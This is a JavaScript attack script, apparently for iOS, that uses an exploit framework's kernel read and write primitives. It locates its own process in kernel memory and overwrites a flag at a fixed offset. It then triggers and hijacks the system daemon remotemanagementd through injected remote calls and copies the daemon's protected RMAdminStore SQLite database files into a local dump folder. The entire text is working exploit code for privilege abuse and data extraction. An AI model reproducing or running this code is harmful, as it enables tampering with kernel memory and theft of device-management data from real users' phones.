function kraw(a){ return BigInt(lara.kread64('0x'+a.toString(16))); }
function norm(v){ if (typeof v === 'bigint') v='0x'+v.toString(16); return BigInt(lara.stripPtr(String(v))); }
function kptr(a){ return norm(kraw(a)); }
function hexVal(s){ return BigInt.asIntN(64, lara.hexToBigInt(s)); }
var out={}; var t0=Date.now();
out.sb=lara.rc.initSpringboard();
var flagAddr=null;
try {
  var my=lara.ownProc(); var proc=BigInt(lara.stripPtr(my.proc));
  var ro=kptr(proc+24n), task=kptr(ro+8n), vm=kptr(task+40n);
  var first=kptr(vm); var textStart=kraw(first+16n); flagAddr=textStart+0x805140n;
  out.flagAddr='0x'+flagAddr.toString(16);
  var before=lara.readBytes('0x'+flagAddr.toString(16),4);
  if (!(before[0]===0&&before[1]===0&&before[2]===0&&before[3]===0)) throw new Error('flag not zero: '+before);
  lara.writeBytes('0x'+flagAddr.toString(16), [1,0,0,0]);
} catch(e){ out.flagErr=String(e); }
if(!out.flagErr){
  try { if(!lara.procExists('remotemanagementd')) lara.notify('com.apple.remotemanagement.accountsChanged'); } catch(e){}
  var up=false; for(var i=0;i<150;i++){ if(lara.procExists('remotemanagementd')){up=true;break;} lara.sleep(20); }
  out.up=up; out.pid=lara.pidOf('remotemanagementd');
  if (up) {
    try { out.slide=lara.sharedSlideInfo('remotemanagementd'); out.daemon=lara.rc.initDaemon(); } catch(e){ out.initErr=String(e); }
  }
  try { lara.writeBytes('0x'+flagAddr.toString(16), [0,0,0,0]); } catch(e){ out.flagResetErr=String(e); }
  if(out.daemon && out.daemon.ok){
    var base='/private/var/mobile/Library/Application Support/com.apple.remotemanagementd/';
    var home=lara.home(); var dir=home+'/Documents/rmdump';
    try { lara.mkdir(dir); } catch(e){ out.mkdirErr=String(e); }
    var buf=lara.rc.alloc('remotemanagementd', 1048576);
    out.buf=buf;
    function copyFile(name, destName, chunk){
      var p=base+name; var st={};
      try {
        var pstr=lara.rc.allocString('remotemanagementd', p);
        var fdRes=lara.rc.call('remotemanagementd','open',[pstr,0]);
        var fd=hexVal(fdRes);
        if (fd < 0n) { st.err='open failed '+fdRes; lara.rc.free('remotemanagementd',pstr); return st; }
        var fdArg='0x'+fd.toString(16);
        var total=lara.rc.fileSize('remotemanagementd', p);
        st.size=total; st.parts=[]; var off=0, idx=0;
        while(off < total){
          var want=Math.min(chunk, total-off);
          var n=hexVal(lara.rc.call('remotemanagementd','pread',[fdArg, buf, want, off]));
          if(n<=0n){ st.err='pread failed n='+n.toString()+' at '+off; break; }
          var b64=lara.rc.memReadBase64('remotemanagementd', buf, Number(n));
          var fname=destName+'_'+('0000'+idx).slice(-4)+'.bin';
          lara.writeFileBase64(dir+'/'+fname, b64);
          st.parts.push(fname+':'+n.toString());
          off += Number(n); idx++;
        }
        lara.rc.call('remotemanagementd','close',[fdArg]);
        lara.rc.free('remotemanagementd', pstr);
        st.bytesCopied=off; st.partCount=idx;
      } catch(e){ st.err=String(e); }
      return st;
    }
    out.wal=copyFile('RMAdminStore-Local.sqlite-wal','wal',262144);
    out.shm=copyFile('RMAdminStore-Local.sqlite-shm','shm',65536);
    out.main0=copyFile('RMAdminStore-Local.sqlite','main',1048576);
    try { lara.rc.free('remotemanagementd', buf); } catch(e){}
  }
}
out.elapsedMs=Date.now()-t0;
JSON.stringify(out);
